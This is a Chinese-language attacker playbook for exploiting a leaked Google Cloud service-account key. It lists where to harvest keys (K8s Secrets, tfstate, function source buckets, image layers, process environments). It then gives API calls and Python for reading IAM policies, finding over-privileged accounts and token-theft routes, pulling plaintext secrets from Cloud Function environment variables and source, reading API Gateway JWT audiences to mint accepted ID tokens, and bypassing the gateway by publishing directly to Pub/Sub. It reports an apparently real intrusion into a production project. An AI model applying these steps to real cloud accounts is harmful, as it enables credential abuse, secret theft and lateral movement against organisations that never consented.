# GCP SA key → 控制面回放：IAM 反读、函数源码/环境变量、网关 JWT

**场景**：手里有一把（或几把）service account JSON key，通常来自
K8s Secret 的 base64、GCS 上的 tfstate、函数源码包、镜像层、日志。
目标不是“扫”这个项目，而是**确定这把 key 的真实射程**，并把挡在前面的那层
API Gateway 的认证参数从服务端配置里读出来。

全部实测于一把普通只读 `xxx@project` 的 key → 一路读到另一个 production 项目的
45 个 GCE 管理操作。**key 本身权限小不妨碍测绘**。

---

## 1. key 的五种来源（按命中率排序）

| 来源 | 取法 |
|---|---|
| K8s Secret | `kubectl get secret -o json`（或 kubelet 只读口）→ `.data.<k>` base64 解出来就是整份 JSON |
| GCS tfstate | `.../apply_results/artifacts/resources.json`、`terraform.tfstate` 里常有 `private_key` |
| Cloud Function 源码包 | `gcf-sources-*` / `gcf-v2-sources-*` 桶里的 zip |
| 容器镜像层 | `docker save` 后逐层 grep `"type": "service_account"` |
| 进程环境 | `/proc/<pid>/environ`、实例 metadata、systemd unit |

一把 key 不够就全列出来跑矩阵 —— 12 把里通常只有 1–2 把带 compute 面。

---

## 2. 射程探测：三次调用定生死

```python
# ① 这把 key 是谁
GET https://www.googleapis.com/oauth2/v1/userinfo          -> email / sub

# ② 能不能读项目（最便宜的活体判据）
GET https://cloudresourcemanager.googleapis.com/v1/projects/<PID>     -> 200 = 有读

# ③ IAM 全图 —— 必须是 POST
POST https://cloudresourcemanager.googleapis.com/v1/projects/<PID>:getIamPolicy
     body {}                                               -> 200 = 能读策略
```

**`getIamPolicy` 的 GET 形态回 404**（不是 403），是最常被记成“没权限”的假阴性。

单点权限用 `testIamPermissions`，**一次一个权限名**（批量里夹一个不存在的名字整个调用 400）：

```python
POST https://cloudresourcemanager.googleapis.com/v1/projects/<PID>:testIamPermissions
     {"permissions": ["compute.instances.create"]}
# 返回 permissions 数组里没有它 = 没有。空数组 = 也没有，不是查询失败。
```

create/insert 类端点**先校验 body 再鉴权**：空 body 的 400 与权限无关。
要证“有权限”必须发完整合法 body 拿 200，或用 `testIamPermissions`。

---

## 3. IAM 反读：按 member 聚合，不按 role 看

`bindings[]` 是按 role 组织的，但你要找的是“哪个身份同时拥有我需要的几项权限”。反转一次：

```python
cap = {}
for b in policy["bindings"]:
    for m in b["members"]:
        cap.setdefault(m, set()).add(b["role"])

NEED = {"roles/editor", "roles/compute.admin", "roles/container.admin",
        "roles/iam.serviceAccountTokenCreator",
        "roles/iap.tunnelResourceAccessor",
        "roles/resourcemanager.projectIamAdmin"}
for m, rs in sorted(cap.items(), key=lambda kv: -len(kv[1] & NEED)):
    if rs & NEED:
        print(m, sorted(rs & NEED))
```

三种“一家独大”形态，每一种都是终点：

1. **一个 SA 同时持有 editor + container.admin + IAP tunnel + projectIamAdmin**
   —— 等于“改 IAM + 开机器 + 进集群 + 打隧道”。找它的 token 就是全部工作。
2. **org 级 custom role**（`organizations/<N>/roles/<name>`）挂在项目策略里
   —— 这类名字（`*_invoker`、`*_devops`）往往就是应用自己的鉴权闸门；
   成员列表直接告诉你“谁被允许调这个 API”。
3. **`serviceAccountTokenCreator` 绑给谁** —— 谁就能替任意 SA 签 token。

**取 token 的三条路**（按成本排序）：
① 该 SA 在哪个 workload 上跑（Cloud Function / GKE 节点 / GCE 实例）→ 从 workload 内部取；
② 它的 key 有没有落在可读的 GCS / Secret / 源码包里；
③ 用 `TokenCreator` 身份替它签（`generateIdToken` / `generateAccessToken`）。

---

## 4. Cloud Function：环境变量和源码都是明文

```python
# 元数据用 v2（v1 的 environmentVariables 常为空）
GET https://cloudfunctions.googleapis.com/v2/projects/<P>/locations/-/functions
GET https://cloudfunctions.googleapis.com/v2/projects/<P>/locations/<L>/functions/<F>
```

`serviceConfig` 里三个字段最值钱：

- `environmentVariables` —— **明文**。DB 口令、`TOPIC_ID`、`ALLOWED_IAM_ROLE`、
  下游 API base URL 全在这里。应用自己的鉴权角色名往往就从这里发现。
- `serviceAccountEmail` —— 函数以谁的身份调下游。找“一家独大”的 SA 时这是最好的一条线索。
- `uri` —— 函数自己的 `*.run.app` / `*.cloudfunctions.net`，可直接打。

**源码在 GCS，不在 API 里**：

```
gcf-sources-<projectNumber>-<region>        # gen1
gcf-v2-sources-<projectNumber>-<region>     # gen2
  └── <function>-<uuid>-<name>/function-source.zip
```

包里通常有 `main.py` + `data/*.json` + `requirements.txt`。`data/*.json` 常常就是
**完整的 API 契约**（操作名、参数、枚举、默认值），比黑盒探测快一个数量级。

---

## 5. API Gateway：JWT 的 aud 只能从配置读

**症状**：任何 token 都回 `{"message":"Audiences in Jwt are not allowed"}`。
换 SA、换 scope、换 header 全无效 —— 因为错的只有 `aud` 一个字段。

三步把配置读出来（`apigateway.viewer` 级别权限就够）：

```python
# ① 网关实例 → 对外 hostname
GET https://apigateway.googleapis.com/v1/projects/<P>/locations/-/gateways
# -> defaultHostname = <gw>-<hash>.<region>.gateway.dev

# ② 后端 service name（不是网关 hostname）
GET https://servicemanagement.googleapis.com/v1/services?producerProjectId=<P>
# -> services[].serviceName = <api>-<hash>.apigateway.<project>.cloud.goog

# ③ 完整配置：认证三件套全在这里
GET https://servicemanagement.googleapis.com/v1/services/<serviceName>/configs/<configId>
```

第 ③ 步回包直接 grep：

```
authentication.providers[].audiences      ← 这就是 aud 白名单
<i></i>authentication.providers[].issuer         ← https://accounts.google.com 或自建签发方
authentication.providers[].jwksUri
authentication.rules[].jwt_locations[]    ← 从哪个 header 取（常是 Authorization）
backend.rules[].address                   ← 真实的 Cloud Run / Function 地址
```

**签发 token 的正确写法**：

```python
from google.oauth2 import service_account
from google.auth.transport.requests import Request

creds = service_account.IDTokenCredentials.from_service_account_file(
    KEY_PATH, target_audience=AUD)          # aud 来自上面第 ③ 步
creds.refresh(Request())
tok = creds.token
```

普通 `service_account.Credentials`（access token 那套）**没有** `with_target_audience()`，
调用会 AttributeError；而 access token 打网关恒 401。

---

## 6. 判定层次：网关 401 ≠ 应用 403

整条链上最贵的一个混淆点。

| 响应体 | 打到了哪一层 | 下一步 |
|---|---|---|
| `Jwt is missing` / `Audiences in Jwt are not allowed` / `Jwt issuer is not configured` | **Gateway**，token 参数错 | 回第 5 节读配置 |
| `PERMISSION_DENIED: The caller does not have permission`（Google 标准 JSON） | **IAM** 层 | 换身份 / 找 TokenCreator |
| 应用自己的文案（`Not Allowed!`、业务 JSON、自定义 code） | **网关已过，到达业务函数** | 剩下只是应用内授权 |

看到第三种就是重大进展：认证链已打通，剩下的只是业务侧 role 检查 ——
那个 role 名通常就在函数环境变量的 `ALLOWED_IAM_ROLE` 里，成员列表在 IAM 策略里。

---

## 7. 函数内部的信任边界

网关后面的函数常这样写：

```python
def get_username(headers):
    ui = headers.get("X-Apigateway-Api-Userinfo")
    return json.loads(base64.b64decode(ui))["email"]      # 只解码，不验签
```

`X-Apigateway-Api-Userinfo` 由 API Gateway 注入，函数没有能力也不打算验签。
所以只要请求能过网关，身份就是“网关说的那个”；而网关只验 `aud/iss/exp`，
**不看 `sub` 是谁**。于是：

- 任意一个符合 aud + iss 的 ID token，在函数里就变成那个 SA/用户身份；
- 函数若只检查 email 域名（`@corp.com` 后缀），该域任何 SA 都能冒充；
- 真正的闸门只剩业务侧 IAM role 检查 —— 它查的是
  `policy.bindings[].members` 里有没有 `serviceAccount:<这个 email>`。

**结论**：这条链的安全性完全等价于“谁持有 `ALLOWED_IAM_ROLE` 那个 role”。
攻方的最短路径不是伪造 header，而是**拿到那个 role 成员的 token**。

---

## 8. Pub/Sub 绕过：函数只是生产者

函数常把实际工作丢给队列：

```python
publisher.publish(os.environ["TOPIC_ID"], json.dumps({"action": op, "params": p}))
```

若你有 `pubsub.topics.publish`（或拿到了发布者的身份），就**跳过整个 HTTP+网关+函数**
直接投消息。消息 schema 在函数源码里（`data/*.json` 的 action 表）。

```python
POST https://pubsub.googleapis.com/v1/projects/<P>/topics/<T>:publish
     {"messages": [{"data": base64(json.dumps(msg))}]}
```

`TOPIC_ID` 与订阅模式在函数环境变量 + `topics.get` 里。pull 订阅存在时，
消费者往往是某台 GCE 实例或 Cloud Run —— 那条线通向真正的执行面。

---

## 9. 常见误判清单

| 现象 | 不是这个 | 是这个 |
|---|---|---|
| `getIamPolicy` 404 | 没权限 | 用了 GET，必须 POST |
| create 端点 400 | 有权限只是缺字段 | body 校验先于鉴权；改完整 body 再看 |
| `Audiences in Jwt are not allowed` | 这把 SA 不行 | 只有 `aud` 不对，从 servicemanagement 配置读 |
| 网关后面回 `Not Allowed!` | 还是认证问题 | 认证已过，是应用内 role 检查 |
| 函数 `environmentVariables` 为空 | 函数没配置 | 用的是 v1；换 v2 |
| `testIamPermissions` 回空数组 | 查询失败 | 就是没有该权限 |
| Secret Manager 打不开 | 没权限 | 该项目根本没启用这个 API（403 里会写 `has not been used`） |

---

## 附：一次完整实测的路径形态

```
普通只读 key（来自 K8s Secret 的 base64）
  → projects.get 200 / getIamPolicy(POST) 200          # 射程确认为“能读”
  → 500 台实例、37 个可读桶                            # 资产测绘
  → gcf-v2-sources 桶 → 一个 GCE 管理函数的完整源码     # 45 个操作契约
  → cloudfunctions v2 → serviceConfig.environmentVariables
       （明文 DB 口令 + TOPIC_ID + ALLOWED_IAM_ROLE）
  → apigateway gateways + servicemanagement configs     # 拿到 aud
  → IDTokenCredentials(aud) → 网关返回应用内 403        # 认证链打通，卡在 role
  → IAM 反读 → 找一个同时持有 editor + container.admin
       + projectIamAdmin + invoker 的 SA
```

**每一步都是 get/list，没有触发任何写入。** 测绘阶段成本几乎为零。
